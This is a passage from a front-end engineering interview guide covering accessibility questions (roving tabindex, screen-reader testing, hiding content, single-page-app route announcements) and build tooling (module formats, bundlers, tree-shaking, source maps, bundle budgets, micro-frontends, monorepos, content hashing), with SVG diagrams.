  <polyline fill="none" stroke="var(--accent)" stroke-width="2.2" points="98.0,128.0 98.0,148.0 200.0,148.0 200.0,169.0"/>
  <path d="M200.0,176.0L196.0,169.0L204.0,169.0Z" fill="var(--accent)"/>
  <text x="210" y="152" text-anchor="start" font-size="11.5" fill="currentColor" fill-opacity=".85">right arrow moves the 0</text>
  <text x="200" y="243" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">The next Tab leaves the whole group.</text>
</svg>
```

The mechanism: exactly **one** item in the group has `tabindex="0"` (it's the group's single tab stop); every other item has `tabindex="-1"` (focusable by script but skipped by Tab). Arrow keys move the `0` to the newly-focused item and set the previous one back to `-1`, calling `.focus()` on the new one.

```text
Tab lands here ↓
[ Bold(0) ] [ Italic(-1) ] [ Underline(-1) ]     ← one tab stop
press → :
[ Bold(-1) ] [ Italic(0) ] [ Underline(-1) ]     ← focus roves
```

Why it exists: without it, a toolbar of 10 buttons is **10 separate Tab stops**, forcing keyboard users to tab through every one to get past the toolbar — tedious and non-standard. Native widgets (a real radio group, a `<select>`) behave this way already: Tab enters the group, arrows move within, Tab leaves. Roving tabindex reproduces that expected behaviour for custom composite widgets.

The alternative is **`aria-activedescendant`** (focus stays on a container, an attribute points at the active child) — better for comboboxes where focus should stay on an input. Roving tabindex is the go-to for toolbars, menus, and tab lists where real DOM focus should move.

### Q14. How do you test accessibility?

Three complementary layers — none alone is sufficient, and the automated one catches the *least*:

1. **Automated tooling** — run **axe** (via the browser extension, `@axe-core/react`, or in CI with Playwright/jest-axe) and Lighthouse's a11y audit. These catch mechanical issues: missing `alt`, missing form labels, low colour contrast, invalid ARIA, duplicate ids. But automated tools catch only ~**30–40%** of issues — they can't judge whether focus order makes sense or whether an announcement is meaningful.

2. **Keyboard-only testing** — put the mouse away and Tab through the whole flow. Can you reach every control? Is the order logical? Is there a **visible focus indicator** at all times? Can you operate everything (Enter/Space/arrows/Escape)? Does focus get trapped in or correctly returned from modals? This finds the focus-management bugs automation misses.

3. **Screen-reader testing** — actually listen with **VoiceOver** (macOS/iOS), **NVDA** (Windows), or **TalkBack** (Android). Are elements announced with a correct role and name? Are dynamic updates (errors, results) announced via live regions? This is the ground truth — it's what real users experience.

The senior framing: bake **axe into CI** to catch regressions cheaply, but treat it as a floor, not a ceiling — the meaningful bugs (focus order, keyboard operability, sensible announcements) require **manual keyboard and screen-reader passes**. And query-by-role tests (Testing Library) double as a11y checks, since they fail when an element has no accessible role/name.

### Q15. What's the difference between `aria-hidden`, `display:none`, and `visibility:hidden` for hiding content?

They hide from **different audiences**, which is exactly what trips people up:

| Method | Removed from accessibility tree | Removed visually | Removed from layout | Focusable? |
|---|---|---|---|---|
| `display:none` | **Yes** | Yes | Yes | No |
| `visibility:hidden` | **Yes** | Yes | No (keeps space) | No |
| `aria-hidden="true"` | **Yes** | **No** (still visible) | No | **Yes (still!)** |
| visually-hidden CSS clip | **No** (stays announced) | Yes | No | Yes |

- **`display:none` / `visibility:hidden`** — hide from *everyone*, including screen readers. Use for content that's genuinely not available yet (a collapsed panel).
- **`aria-hidden="true"`** — hides from screen readers **only**; the content stays visible on screen. Use for decorative/duplicate content (a purely decorative icon next to a text label, or an icon whose meaning is already in the accessible name).
- **Visually-hidden** (a `.sr-only` CSS class that clips the element to 1px) — the *opposite*: hidden from sighted users but **still announced**. Use for screen-reader-only context ("Search:" before an icon-only search input, or extra label text).

The dangerous mistake is `aria-hidden="true"` on a **focusable** element (or an ancestor of one): keyboard users can still Tab to it, but the screen reader won't announce it — a "focused but silent" element that's deeply disorienting. Match the hiding technique to *who* should and shouldn't perceive the content.

### Q16. A screen reader user says your single-page app is "silent" when they navigate. What's wrong and how do you fix it?

The core problem: **an SPA route change swaps DOM content without a real page navigation, so nothing tells the screen reader anything happened.** On a normal page load, the browser resets focus and announces the new page title; client-side routing does neither. The user activates a link, focus stays on the now-removed link (or gets dumped to `<body>`), the new content renders silently, and they're lost.

The fixes, applied together on every route change:

- **Move focus** to the new view — set `tabindex="-1"` on the main content container or the page's `<h1>` and call `.focus()` on it after render. This both signals "you're somewhere new" and puts the reading cursor in the right place.
- **Announce the new page** — update `document.title` (helps everyone, including tab/history) *and* push the page name into an `aria-live="polite"` region / a `role="status"` element so it's spoken.
- **Manage scroll** — reset scroll to top (or to the target) so focus and viewport agree.
- Use a **route announcer** — many frameworks ship one (Next.js, React Router have patterns); it's a persistent live region that speaks the new route's title on each navigation.

```javascript
function onRouteChange(title) {
  document.title = title;
  liveRegion.textContent = `${title} page loaded`;   // announce
  mainHeading.focus();                                // move focus into new view
}
```

The underlying lesson connects back to the Rendering Strategies and History API topics: **client-side routing removes the browser behaviours (focus reset, title announcement) that full navigations provide for free, and you must re-implement them** — otherwise the app is functional for mouse users and unusable for keyboard and screen-reader users.
## Front-End Architecture & Build Tooling

### Summary

**What this topic covers**

How a modern front end is actually built and organized before a single byte reaches the browser: the **module systems** your source is written in (ESM vs CommonJS vs UMD), the **bundlers** that turn hundreds of modules into a handful of downloadable files (webpack, Vite, esbuild, Rollup), the **transforms** in between (Babel/SWC/TypeScript transpilation, source maps), and the optimizations that keep the shipped bundle small (**tree-shaking**, code splitting, minification, long-term caching via content hashes). It also covers the organizational scale-up: **monorepos**, **micro-frontends** (module federation), and the dependency-management discipline of watching what every `npm install` costs your users. The 16 questions here connect the authoring-time story to the runtime cost the browser pays — which is why this topic sits next to the loading-performance material. Nothing here is framework-specific; a bundle is a bundle whether the source is React, Vue, or hand-written vanilla.

**Mental model**

Think of the build as a **pipeline that trades developer ergonomics for a small, cacheable payload**. You write many small modules using modern syntax and TypeScript because that's pleasant for humans; the browser wants few files, old-enough syntax, and no dead code. The bundler is the machine that reconciles those: it walks the **module graph** starting from an entry point, resolves every `import`, applies transforms (transpile TS/JSX, down-level syntax), drops unreferenced exports (tree-shaking), and emits chunks with content-hashed filenames so a CDN can cache them forever. There are two distinct modes: the **dev server** (fast feedback — Vite serves native ESM unbundled, esbuild/SWC transform on demand, HMR swaps modules without a reload) and the **production build** (slow, thorough — bundle, minify, split, hash). Getting the mental model right means always asking two questions about any tooling choice: *what does this cost the user's download and parse budget*, and *what does this cost my team's build and iteration time*. Those are usually in tension.

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 301" role="img" aria-label="The bundler walks the module graph from the entry, drops an unused export and emits hashed chunks" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text fill="currentColor" font-size="12.5" font-weight="600" x="200" y="15" text-anchor="middle">From module graph to chunks</text>
  <text fill="currentColor" font-size="12.5" font-weight="600" x="110" y="48" text-anchor="middle">Module graph</text>
  <text fill="currentColor" font-size="12.5" font-weight="600" x="321" y="48" text-anchor="middle">Output</text>
  <rect fill="currentColor" fill-opacity=".06" stroke="currentColor" stroke-opacity=".45" stroke-width="1.3" x="60" y="60" width="100" height="28" rx="8"/>
  <text fill="currentColor" font-size="12.5" font-weight="600" x="110" y="78.1" text-anchor="middle">entry: main.ts</text>
  <rect fill="currentColor" fill-opacity=".06" stroke="currentColor" stroke-opacity=".45" stroke-width="1.3" x="10" y="122" width="92" height="28" rx="8"/>
  <text fill="currentColor" font-size="12.5" font-weight="600" x="56" y="140.1" text-anchor="middle">cart.ts</text>
  <rect fill="currentColor" fill-opacity=".06" stroke="currentColor" stroke-opacity=".45" stroke-width="1.3" x="118" y="122" width="92" height="28" rx="8"/>
  <text fill="currentColor" font-size="12.5" font-weight="600" x="164" y="140.1" text-anchor="middle">utils.ts</text>
  <rect fill="currentColor" fill-opacity=".06" stroke="currentColor" stroke-opacity=".45" stroke-width="1.3" x="10" y="226" width="92" height="28" rx="8"/>
  <text fill="currentColor" font-size="12.5" font-weight="600" x="56" y="244.1" text-anchor="middle">library</text>
  <polyline stroke="currentColor" stroke-opacity=".8" stroke-width="1.8" fill="none" points="100,88 71.8,114.5"/>
  <path fill="currentColor" fill-opacity=".8" d="M66,120L68.7,111.2L74.9,117.8Z"/>
  <polyline stroke="currentColor" stroke-opacity=".8" stroke-width="1.8" fill="none" points="120,88 148.2,114.5"/>
  <path fill="currentColor" fill-opacity=".8" d="M154,120L145.1,117.8L151.3,111.2Z"/>
  <polyline stroke="currentColor" stroke-opacity=".8" stroke-width="1.8" fill="none" points="56,150 56,216"/>
  <path fill="currentColor" fill-opacity=".8" d="M56,224L51.5,216L60.5,216Z"/>
  <rect fill="currentColor" fill-opacity=".06" stroke="currentColor" stroke-opacity=".45" stroke-width="1.3" x="118" y="178" width="92" height="24" rx="8"/>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="164" y="194.1" text-anchor="middle">format()</text>
  <rect fill="none" stroke="currentColor" stroke-opacity=".45" stroke-width="1.2" stroke-dasharray="4 3" x="118" y="208" width="92" height="24" rx="8"/>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="164" y="224.1" text-anchor="middle">parse()</text>
  <polyline stroke="currentColor" stroke-opacity=".4" stroke-width="1.3" fill="none" points="164,150 164,178"/>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="164" y="248" text-anchor="middle">never imported,</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="164" y="263" text-anchor="middle">so it is dropped</text>
  <rect fill="var(--accent)" fill-opacity=".25" stroke="var(--accent)" stroke-width="1.4" x="252" y="60" width="138" height="58" rx="8"/>
  <text fill="currentColor" font-size="12.5" font-weight="600" x="321" y="78.1" text-anchor="middle">app.9f2a1c.js</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="321" y="93.1" text-anchor="middle">your code, minified</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="321" y="108.1" text-anchor="middle">and transpiled</text>
  <rect fill="var(--accent)" fill-opacity=".25" stroke="var(--accent)" stroke-width="1.4" x="252" y="130" width="138" height="44" rx="8"/>
  <text fill="currentColor" font-size="12.5" font-weight="600" x="321" y="148.6" text-anchor="middle">vendor chunk</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="321" y="163.6" text-anchor="middle">changes rarely</text>
  <rect fill="var(--accent)" fill-opacity=".25" stroke="var(--accent)" stroke-width="1.4" x="252" y="186" width="138" height="44" rx="8"/>
  <text fill="currentColor" font-size="12.5" font-weight="600" x="321" y="204.6" text-anchor="middle">route chunk</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="321" y="219.6" text-anchor="middle">loads on demand</text>
  <rect fill="none" stroke="currentColor" stroke-opacity=".45" stroke-width="1.2" stroke-dasharray="4 3" x="5" y="56" width="210" height="214" rx="8"/>
  <polyline stroke="var(--accent)" stroke-width="2.4" fill="none" points="216,152 242,152"/>
  <path fill="var(--accent)" d="M250,152L242,156.5L242,147.5Z"/>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="321" y="250" text-anchor="middle">names carry a hash,</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="321" y="265" text-anchor="middle">so cache them for good</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="200" y="290" text-anchor="middle">Dropping needs static ESM and no side effects.</text>
</svg>
```

**Key terms**

- **Module system** — the contract for how files import/export. **ESM** (`import`/`export`, static, tree-shakeable, the standard) vs **CommonJS** (`require`/`module.exports`, dynamic, Node's legacy default) vs **UMD** (a wrapper that works as ESM, CJS, or a global).
- **Bundler** — tool that resolves the module graph into deployable chunks (webpack, Rollup, Vite, Parcel).
- **esbuild / SWC** — Go/Rust transpilers-and-bundlers that are 10–100× faster than Babel; power modern dev servers.
- **Transpilation** — rewriting modern/typed syntax to browser-compatible JS (Babel, SWC, `tsc`). TypeScript types are *erased*, not checked, by most transpilers.
- **Source map** — a `.map` file mapping compiled output back to original source so DevTools shows your real code.
- **Tree-shaking** — dead-code elimination across the module graph; drops unimported exports. Needs static ESM.
- **Code splitting** — breaking the bundle into chunks loaded on demand (route- or `import()`-based).
- **Content hash** — a filename fragment derived from file contents (`app.9f2a1c.js`) enabling immutable, long-term caching.
- **Chunk / vendor chunk** — an output file; the vendor chunk holds rarely-changing `node_modules` so it caches independently of app code.
- **Micro-frontend** — independently built/deployed front-end fragments composed at runtime (often via Module Federation).
- **Monorepo** — one repo, many packages (Turborepo/Nx/pnpm workspaces), shared tooling and cached builds.
- **Bundle budget** — an enforced size ceiling (e.g. "≤170KB gzipped JS on the critical path") that fails CI when exceeded.

**Why interviewers ask this**

Build tooling is where junior and senior front-end engineers separate most visibly. A junior can `npm run build` and ship; a senior knows *why the bundle is 800KB*, can read a bundle analysis, knows that adding `moment` or a whole icon library costs users real seconds, and can explain the tree-shaking preconditions instead of assuming it "just works." Interviewers probe here to see whether you treat the browser's download/parse/execute budget as a first-class constraint or an afterthought. They also want to know you understand the difference between **build-time** and **run-time** cost — that shipping less JavaScript is usually the highest-leverage performance work available, and that tooling decisions (ESM vs CJS deps, code splitting, micro-frontends) directly determine it. Getting concrete — "I'd run the analyzer, find the duplicated lodash, switch to per-method imports" — signals someone who has actually shipped and maintained a real front end.

**Common confusions**

- "Tree-shaking removes anything unused." Only for **static ESM** with no side effects; CommonJS `require` and modules with side effects (or missing `sideEffects: false`) defeat it.
- "A bundler and a transpiler are the same." Babel/SWC transform one file's syntax; a bundler resolves the whole graph and emits chunks. Vite/webpack orchestrate transpilers under the hood.
- "Vite doesn't bundle." In **dev** it serves native ESM largely unbundled; in **production** it bundles with Rollup. Two different code paths.
- "Micro-frontends are just good architecture." They add runtime and operational cost; they help large multi-team orgs and hurt small ones.
- "TypeScript checks types during the build." Most bundlers (esbuild/SWC/Babel) **strip** types without checking; type-checking is a separate `tsc --noEmit` step.
- "Content hashing is a nice-to-have." It's the mechanism that makes `Cache-Control: immutable, max-age=1yr` safe — without it you can't cache aggressively.

**What follows from this topic**

Everything the bundler emits becomes the browser's problem, so this topic feeds directly into the loading-performance and Core Web Vitals material (code splitting → smaller LCP-critical JS; content hashes → the HTTP-cache story), and into the runtime-performance topic (less JS parsed = a freer main thread). The module-system discussion connects to the JS-engine and event-loop internals covered earlier. When you reach the **Scenario & Interview Playbooks** topic, "cut the bundle size" is a direct application of everything here. Cross-reference the Testing primer for how these builds get validated in CI.

### Q1. What is the difference between ESM, CommonJS, and UMD?

Three module formats you'll meet constantly:

**ESM (ES Modules)** — the standard, `import`/`export`. Crucially **static**: imports are resolved before execution, which is what makes tree-shaking possible. Runs natively in browsers (`<script type="module">`) and modern Node.

**CommonJS (CJS)** — Node's legacy format, `require()`/`module.exports`. **Dynamic**: `require` is a function call evaluated at runtime, so a bundler generally can't statically know what's used → weaker tree-shaking. Still the format a huge chunk of `node_modules` ships in.

**UMD (Universal Module Definition)** — a wrapper that detects its environment and works as AMD, CJS, or a browser global (`window.MyLib`). Common for libraries that predate ESM ubiquity.

```javascript
// ESM — static, tree-shakeable
import { debounce } from 'lodash-es';
export function setup() {}

// CommonJS — dynamic, evaluated at runtime
const { debounce } = require('lodash');
module.exports = { setup };
```

The practical consequence: prefer ESM builds of dependencies (`lodash-es` over `lodash`) so the bundler can shake unused code. Mixing the two (`import` a CJS package) works via interop but can silently pull the whole package in.

### Q2. What does a bundler actually do?

A bundler starts from one or more **entry points** and:

1. **Builds the module graph** — parses each file, resolves every `import`/`require` to a real file (following `node_modules` resolution, aliases, extensions).
2. **Transforms** — hands each module to loaders/plugins: transpile TS/JSX to JS, down-level syntax, inline CSS/assets.
3. **Optimizes** — tree-shakes unreferenced exports, minifies, splits into chunks, deduplicates shared modules.
4. **Emits** — writes output chunks with content-hashed names plus a runtime that wires them together, and source maps.

```
entry.js ──imports──> a.js ──> shared.js
   │                            ▲
   └────imports──> b.js ────────┘
        (bundler dedupes shared.js into one chunk)
```

Without a bundler you'd ship dozens/hundreds of separate module requests (bad on HTTP/1.1) with no tree-shaking, no minification, and no way to use `node_modules` in the browser. The bundler is the thing that turns "many small authoring files" into "few small shipping files."

### Q3. Compare webpack, Vite, esbuild, and Rollup. When would you pick each?

| Tool | Written in | Role | Sweet spot |
|---|---|---|---|
| **webpack** | JS | Full bundler + rich plugin/loader ecosystem | Large legacy apps, complex custom builds, Module Federation |
| **Vite** | JS + esbuild/Rollup | Dev server (native ESM) + prod bundler | Default for new apps; fast HMR |
| **esbuild** | Go | Ultra-fast transpiler/bundler | Speed-critical builds, powering other tools |
| **Rollup** | JS | Library bundler, excellent tree-shaking | Publishing libraries; clean ESM output |

**Vite** is the modern default: in dev it serves your source as native ESM (no bundling, so startup is near-instant and HMR is per-module), transforming files on demand with esbuild; in production it bundles with Rollup. **webpack** is the mature workhorse — slower, but its ecosystem and features (Module Federation, exotic loaders) are unmatched, so big established apps stay on it. **esbuild** is the speed engine — 10–100× faster than Babel — but historically thinner on code-splitting/plugin needs, so it's often used *inside* other tools. **Rollup** produces the cleanest output and is the go-to for shipping a library. Pick Vite for a new app, webpack if you need its ecosystem, Rollup to publish a package, esbuild when raw speed dominates.

### Q4. What is tree-shaking and what conditions must hold for it to work?

Tree-shaking is **dead-code elimination across the module graph** — the bundler drops exports nothing imports, so you ship only what you use.

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 222" role="img" aria-label="utils exports a, b and c, only a is imported, so only a reaches the bundle" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text x="200" y="15" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Tree-shaking drops unused exports</text>
  <rect x="14" y="36" width="118" height="138" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="73" y="54" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">utils.js</text>
  <rect x="28" y="64" width="90" height="28" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="73.0" y="82.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">export a</text>
  <rect x="28" y="100" width="90" height="28" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2" stroke-dasharray="4 3"/>
  <text x="73.0" y="118.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">export b</text>
  <rect x="28" y="136" width="90" height="28" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2" stroke-dasharray="4 3"/>
  <text x="73.0" y="154.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">export c</text>
  <rect x="178" y="58" width="92" height="40" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="224" y="75" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">app code</text>
  <text x="224" y="90" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">import { a }</text>
  <polyline fill="none" stroke="var(--accent)" stroke-width="2.2" points="118.0,78.0 171.0,78.0"/>
  <path d="M178.0,78.0L171.0,82.0L171.0,74.0Z" fill="var(--accent)"/>
  <polyline fill="none" stroke="var(--accent)" stroke-width="2.2" points="270.0,78.0 293.0,78.0"/>
  <path d="M300.0,78.0L293.0,82.0L293.0,74.0Z" fill="var(--accent)"/>
  <rect x="300" y="36" width="86" height="84" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="343" y="54" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">bundle</text>
  <rect x="312" y="64" width="62" height="28" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="343.0" y="82.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">a</text>
  <text x="140" y="134" text-anchor="start" font-size="11" fill="currentColor" fill-opacity=".85">b and c: nothing imports them, so dropped</text>
  <text x="200" y="198" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">Needs static import/export and no side effects.</text>
  <text x="200" y="214" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">require() generally cannot be analysed this way.</text>
</svg>
```

Preconditions:

- **Static ESM.** `import { x } from 'y'` is statically analyzable; `require()` generally isn't. CommonJS deps often can't be shaken.
- **No (unmarked) side effects.** If importing a module *does* something (registers a global, mutates a prototype), the bundler must keep it. Packages declare `"sideEffects": false` in `package.json` to opt in; misdeclaring it drops needed code.
- **Preserved module structure until analysis.** Transpiling ESM down to CommonJS *before* the bundler sees it (an old Babel default) kills tree-shaking. Keep `import`/`export` intact for the bundler.

```javascript
// utils.js exports a, b, c
import { a } from './utils';  // b and c are shaken out — if utils has no side effects
```

Classic failure: importing from a package's CJS build, or a barrel `index.js` that re-exports everything with side effects, pulls the entire library in. The fix is per-path imports or the ESM build of the dependency.

### Q5. Why do we transpile code, and what's the difference between Babel, SWC, and TypeScript?

We **transpile** to bridge two gaps: (1) syntax the browser doesn't support yet (JSX, some modern JS) → equivalent supported JS, and (2) TypeScript types → plain JS.

- **Babel** — the long-standing JS transpiler; plugin-based, huge ecosystem, but JS-speed (slow on big codebases). Strips TS types, down-levels syntax via presets/targets.
- **SWC** — a Rust reimplementation of the same job; drop-in-ish and far faster. Powers Next.js and others.
- **TypeScript (`tsc`)** — both a **type checker** and a transpiler. This is the key distinction: Babel/SWC/esbuild **erase** types without checking them, so a build can succeed while your types are broken.

That's why real projects run type-checking as a **separate step** (`tsc --noEmit` in CI) while using SWC/esbuild for the fast transform in the actual build. Don't rely on the bundler's transpile step to catch type errors — it isn't looking.

### Q6. What are source maps and why do they matter?

A **source map** (`app.js.map`) is a JSON file that maps positions in the compiled/minified output back to your original source (TS, JSX, pre-minification). With it loaded, DevTools shows your real filenames, variable names, and line numbers when you set breakpoints or read a stack trace — debugging minified `a.js:1:48210` would otherwise be hopeless.

```
//# sourceMappingURL=app.9f2a1c.js.map   ← comment at end of the bundle
```

Practical points: ship source maps to your **error-tracking** service (so production stack traces symbolicate) but consider **not** serving them publicly if the source is sensitive — upload them to the monitoring tool instead, or serve them only to authenticated internal users. Generating them adds build time; `hidden-source-map` emits the file without the linking comment so browsers don't fetch it but tools can still use it.

### Q7. What is a bundle budget and how do you enforce it?

A **bundle budget** is a size ceiling you commit to and enforce automatically — e.g. "critical-path JS ≤ 170KB gzipped," "no route chunk over 250KB." It converts "the app feels heavy" into a CI gate.

Enforcement options:

- **webpack `performance.hints: 'error'`** with `maxAssetSize`/`maxEntrypointSize` — fails the build when a chunk is too big.
- **bundlesize / size-limit** — CLI tools you run in CI that fail the PR if a tracked file grows past its limit.
- **CI check on the analyzer output** — diff bundle size against the base branch and comment on the PR.

The point is to make growth **visible and blocking**. JavaScript size is the single biggest lever on load performance (it's downloaded *and* parsed *and* executed on the main thread), so a budget catches the "someone imported all of `lodash`" regression at PR time instead of after users complain. Tie the number to a device/network target (a mid-tier phone on 4G), not a hunch.

### Q8. How would you analyze and reduce a bundle that's too large?

**Measure first.** Run a bundle analyzer (webpack-bundle-analyzer, Rollup's visualizer, `vite-bundle-visualizer`) to get a treemap of what's actually in each chunk. Look for: giant single dependencies, duplicated packages (two versions of the same lib), whole libraries where you use one function, and code that could be lazy-loaded.

Then, in rough priority order:

1. **Code-split** — lazy-load routes and heavy components with dynamic `import()` so they're not in the initial chunk.
2. **Fix import shape** — `import debounce from 'lodash/debounce'` (or `lodash-es`) instead of `import _ from 'lodash'`.
3. **Replace heavy deps** — swap `moment` (large, non-tree-shakeable) for `date-fns`/`Temporal`; drop a UI kit you use 3 components of.
4. **Dedupe** — resolve duplicate versions (align peer deps, `resolutions`/`overrides`).
5. **Defer the non-critical** — analytics, chat widgets, polyfills behind feature detection.

The meta-point interviewers want: **don't guess, profile.** Show the analyzer, name the biggest offender, and give a concrete swap.

### Q9. What are micro-frontends, and when do they help versus hurt?

**Micro-frontends** extend the microservices idea to the UI: independently built and deployed front-end fragments, composed into one page/app at runtime (commonly via webpack **Module Federation**, which lets one app load code exported by another at runtime, sharing dependencies like a single React copy).

```
   host shell
   ├── loads remote "checkout"  (team A, own deploy)
   ├── loads remote "search"    (team B, own deploy)
   └── shares one React instance across remotes
```

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 238" role="img" aria-label="A host shell loads two remotes deployed by separate teams that share one React" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text x="200" y="15" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Micro-frontends at runtime</text>
  <rect x="130" y="34" width="140" height="32" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="200.0" y="54.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">host shell</text>
  <rect x="14" y="112" width="150" height="46" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="89" y="131" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">checkout</text>
  <text x="89" y="148" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">team A, own deploy</text>
  <rect x="236" y="112" width="150" height="46" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="311" y="131" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">search</text>
  <text x="311" y="148" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">team B, own deploy</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="160.0,66.0 160.0,86.0 89.0,86.0 89.0,105.0"/>
  <path d="M89.0,112.0L85.0,105.0L93.0,105.0Z" fill="currentColor" fill-opacity=".75"/>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="240.0,66.0 240.0,86.0 311.0,86.0 311.0,105.0"/>
  <path d="M311.0,112.0L307.0,105.0L315.0,105.0Z" fill="currentColor" fill-opacity=".75"/>
  <text x="200" y="90" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">loads</text>
  <rect x="115" y="182" width="170" height="28" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="200.0" y="200.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">one shared React</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" stroke-dasharray="5 4" points="89.0,158.0 89.0,196.0 108.0,196.0"/>
  <path d="M115.0,196.0L108.0,200.0L108.0,192.0Z" fill="currentColor" fill-opacity=".75"/>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" stroke-dasharray="5 4" points="311.0,158.0 311.0,196.0 292.0,196.0"/>
  <path d="M285.0,196.0L292.0,192.0L292.0,200.0Z" fill="currentColor" fill-opacity=".75"/>
  <text x="200" y="230" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">Solves a team scaling problem, not a technical one.</text>
</svg>
```

**They help** when you have many teams that must ship independently, a large app where one build/deploy has become a bottleneck, or a gradual migration from a legacy stack — each team owns a slice end to end.

**They hurt** small teams and single-app products: you pay for duplicated dependencies (or fragile version-sharing), a runtime composition layer, harder end-to-end debugging, inconsistent UX across fragments, and more operational surface. For most apps a **monorepo with good module boundaries** gives you the code-organization benefit without the runtime cost. Reach for micro-frontends to solve an *organizational* scaling problem, not a technical one.

### Q10. What problems do monorepos solve, and what do they cost?

A **monorepo** puts many packages/apps in one repository with shared tooling (pnpm/Yarn/npm **workspaces** plus a build orchestrator like **Turborepo** or **Nx**).

**Benefits:** atomic cross-package changes (update a shared UI lib and its consumers in one PR), one version of tooling/lint/TS config, easy code sharing, and **task caching** — Turborepo/Nx skip rebuilding/testing packages whose inputs didn't change, which is the feature that makes big monorepos fast.

**Costs:** the repo gets large (partial clones, sparse checkout help), CI must be smart about only building affected packages, and access control is coarser than many small repos. Contrast with **polyrepo** (one repo per package): cleaner isolation and independent versioning, but painful cross-cutting changes and duplicated tooling.

The deciding factor is usually how often changes cross package boundaries. Frequent cross-cutting changes → monorepo. Truly independent products → polyrepo. Micro-frontends and monorepos are orthogonal: you can (and often do) develop federated micro-frontends inside one monorepo.

### Q11. How does long-term caching via content hashes work?

The trick is to make each asset's filename a function of its **contents**, then cache aggressively and *change the URL* whenever the content changes.

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 218" role="img" aria-label="Only the changed app file gets a new hash and is fetched again, vendor stays cached" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text x="200" y="15" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">A one-line app change, next deploy</text>
  <text x="14" y="44" text-anchor="start" font-size="12.5" font-weight="600" fill="currentColor">File</text>
  <text x="178" y="44" text-anchor="start" font-size="12.5" font-weight="600" fill="currentColor">URL</text>
  <text x="274" y="44" text-anchor="start" font-size="12.5" font-weight="600" fill="currentColor">Browser</text>
  <rect x="14" y="54" width="142" height="28" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="85.0" y="72.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">index.html</text>
  <text x="178" y="72" text-anchor="start" font-size="11.5" fill="currentColor" fill-opacity=".85">same</text>
  <text x="274" y="72" text-anchor="start" font-size="11.5" fill="currentColor" fill-opacity=".85">always rechecks</text>
  <rect x="14" y="92" width="142" height="28" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="85.0" y="110.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">app.&lt;hash&gt;.js</text>
